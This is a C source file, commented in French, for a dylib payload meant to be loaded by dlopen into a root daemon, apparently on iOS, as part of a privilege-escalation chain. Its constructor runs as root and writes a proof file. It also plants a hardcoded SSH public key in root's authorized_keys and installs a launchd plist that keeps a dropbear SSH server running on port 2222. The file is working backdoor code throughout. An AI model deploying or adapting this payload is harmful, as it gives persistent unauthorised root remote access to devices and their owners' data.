/*
 * root_payload.c — charge utile chargee par dlopen dans un daemon root.
 *
 * Le trampoline du signal est dlopen, pas system : le bac a sable d'un daemon
 * peut refuser posix_spawn, alors que dlopen ne lance aucun processus.  Le
 * noyau entre dans dlopen avec x0 = le chemin de cette dylib et x1 = le style
 * d'info (UC_TRAD = 1 = RTLD_LAZY) ; le constructeur ci-dessous s'execute alors
 * en uid 0 dans le daemon.
 *
 * La dylib est compilee a l'etape « Package IPA » et injectee dans le bundle :
 * elle herite ainsi de la signature de l'app, ce qui est indispensable pour que
 * dlopen l'accepte.
 */
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <unistd.h>
#include <sys/stat.h>
#include <sys/types.h>
#include <dlfcn.h>

static const char kPubKey[] =
    "ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIPc09Et7glzL/oEbJ2JNmqCNTkpXwQidbjcB9TlpABlA"
    " terminus-root";

static void write_file(const char *path, const char *content, mode_t mode)
{
    FILE *f = fopen(path, "w");
    if (!f) return;
    fputs(content, f);
    fclose(f);
    chmod(path, mode);
}

static void append_file(const char *path, const char *content, mode_t mode)
{
    FILE *f = fopen(path, "a");
    if (!f) return;
    fputs(content, f);
    fclose(f);
    chmod(path, mode);
}

/* Le repertoire du bundle, deduit du chemin de cette dylib. */
static void bundle_dir(char *out, size_t size)
{
    Dl_info info;
    out[0] = '\0';
    if (!dladdr((void *)(uintptr_t)write_file, &info) || !info.dli_fname) return;
    const char *slash = strrchr(info.dli_fname, '/');
    if (!slash) return;
    size_t n = (size_t)(slash - info.dli_fname);
    if (n + 1 > size) return;
    memcpy(out, info.dli_fname, n);
    out[n] = '\0';
}

__attribute__((constructor))
static void terminus_root(void)
{
    char proof[512];
    char dir[512];
    char line[1024];

    snprintf(proof, sizeof(proof),
        "=== TERMINUS ROOT (dlopen) ===\n"
        "uid=%u euid=%u gid=%u pid=%d\n",
        (unsigned)getuid(), (unsigned)geteuid(), (unsigned)getgid(),
        (int)getpid());
    write_file("/private/var/tmp/T", proof, 0644);

    bundle_dir(dir, sizeof(dir));
    if (dir[0]) {
        snprintf(line, sizeof(line), "bundle=%s\n", dir);
        append_file("/private/var/tmp/T", line, 0644);
    }

    /* la cle publique : le repertoire .ssh de root */
    mkdir("/private/var/root", 0700);
    mkdir("/private/var/root/.ssh", 0700);
    snprintf(line, sizeof(line), "%s\n", kPubKey);
    write_file("/private/var/root/.ssh/authorized_keys", line, 0600);
    append_file("/private/var/tmp/T", "authorized_keys ecrit\n", 0644);

    /* un daemon launchd qui demarre dropbear au prochain chargement : launchd
     * n'est pas dans le bac a sable du daemon, donc il peut lancer le
     * processus que le daemon ne peut pas lancer lui-meme. */
    if (dir[0]) {
        char plist[2048];
        snprintf(plist, sizeof(plist),
            "<?xml version=\"1.0\" encoding=\"UTF-8\"?>\n"
            "<!DOCTYPE plist PUBLIC \"-//Apple//DTD PLIST 1.0//EN\" "
            "\"http://www.apple.com/DTDs/PropertyList-1.0.dtd\">\n"
            "<plist version=\"1.0\">\n"
            "<dict>\n"
            "  <key>Label</key><string>com.terminus.sshd</string>\n"
            "  <key>ProgramArguments</key>\n"
            "  <array>\n"
            "    <string>%s/dropbear</string>\n"
            "    <string>-F</string>\n"
            "    <string>-E</string>\n"
            "    <string>-R</string>\n"
            "    <string>-p</string>\n"
            "    <string>2222</string>\n"
            "  </array>\n"
            "  <key>RunAtLoad</key><true/>\n"
            "  <key>KeepAlive</key><true/>\n"
            "</dict>\n"
            "</plist>\n",
            dir);
        write_file("/Library/LaunchDaemons/com.terminus.sshd.plist", plist,
                   0644);
        append_file("/private/var/tmp/T", "plist launchd ecrit\n", 0644);
    }
}
